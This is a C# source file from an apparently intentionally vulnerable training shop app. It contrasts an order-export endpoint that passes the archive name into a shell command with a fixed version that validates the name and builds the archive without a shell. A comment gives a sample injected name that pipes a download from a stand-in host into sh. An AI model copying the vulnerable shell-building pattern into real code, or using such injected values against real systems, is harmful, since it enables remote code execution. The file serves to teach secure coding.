using System.Diagnostics;
using System.Formats.Tar;
using System.IO.Compression;
using System.Text;
using System.Text.RegularExpressions;
using Microsoft.EntityFrameworkCore;
using VulnShop.Data;
using VulnShop.Security;

namespace VulnShop.Features.Admin;

/// <summary>Admins export the orders as a .tar.gz archive with a name they choose.</summary>
public static partial class ExportEndpoints
{
    public static string ExportDirectory(IConfiguration config) =>
        config["Exports:Path"] is { Length: > 0 } path ? path : Path.Combine(Path.GetTempPath(), "vulnshop-exports");

    // VULNERABLE (ch06): the archive name goes into a shell command line. A name such as
    // "orders; curl https://evil.example/x | sh" runs a second command with the API's permissions.
    public static void MapVulnerableExport(this RouteGroupBuilder group) =>
        group.MapPost("/admin/exports", async (string name, AppDbContext db, IConfiguration config) =>
        {
            var work = await WriteOrdersCsv(db, config);
            var psi = new ProcessStartInfo("/bin/sh", $"-c \"tar -czf '{work}/../{name}.tar.gz' -C '{work}' orders.csv\"");
            using var process = Process.Start(psi)!;
            await process.WaitForExitAsync();
            return Results.Ok(new { file = $"{name}.tar.gz" });
        }).RequireAuthorization(Policies.AdminOnly);

    // FIX (ch06): no shell at all. The name must match a strict pattern, and the archive is built
    // in-process with System.Formats.Tar and GZipStream.
    public static void MapExport(this RouteGroupBuilder group) =>
        group.MapPost("/admin/exports", async (string name, AppDbContext db, IConfiguration config) =>
        {
            if (!SafeName().IsMatch(name)) return Results.BadRequest();

            var work = await WriteOrdersCsv(db, config);
            var target = Path.Combine(ExportDirectory(config), $"{name}.tar.gz");
            await using (var file = File.Create(target))
            await using (var gzip = new GZipStream(file, CompressionLevel.Optimal))
                await TarFile.CreateFromDirectoryAsync(work, gzip, includeBaseDirectory: false);
            return Results.Ok(new { file = $"{name}.tar.gz" });
        }).RequireAuthorization(Policies.AdminOnly);

    [GeneratedRegex("^[a-z0-9-]{1,40}$")]
    private static partial Regex SafeName();

    private static async Task<string> WriteOrdersCsv(AppDbContext db, IConfiguration config)
    {
        var work = new ExportOptions { Directory = Path.Combine(ExportDirectory(config), $"work-{Guid.NewGuid():N}") }.Directory;
        var csv = new StringBuilder("Id,OwnerId,Total,CreatedAt\n");
        foreach (var o in await db.Orders.AsNoTracking().ToListAsync())
            csv.Append($"{o.Id},{o.OwnerId},{o.Total},{o.CreatedAt:O}\n");
        await File.WriteAllTextAsync(Path.Combine(work, "orders.csv"), csv.ToString());
        return work;
    }
}
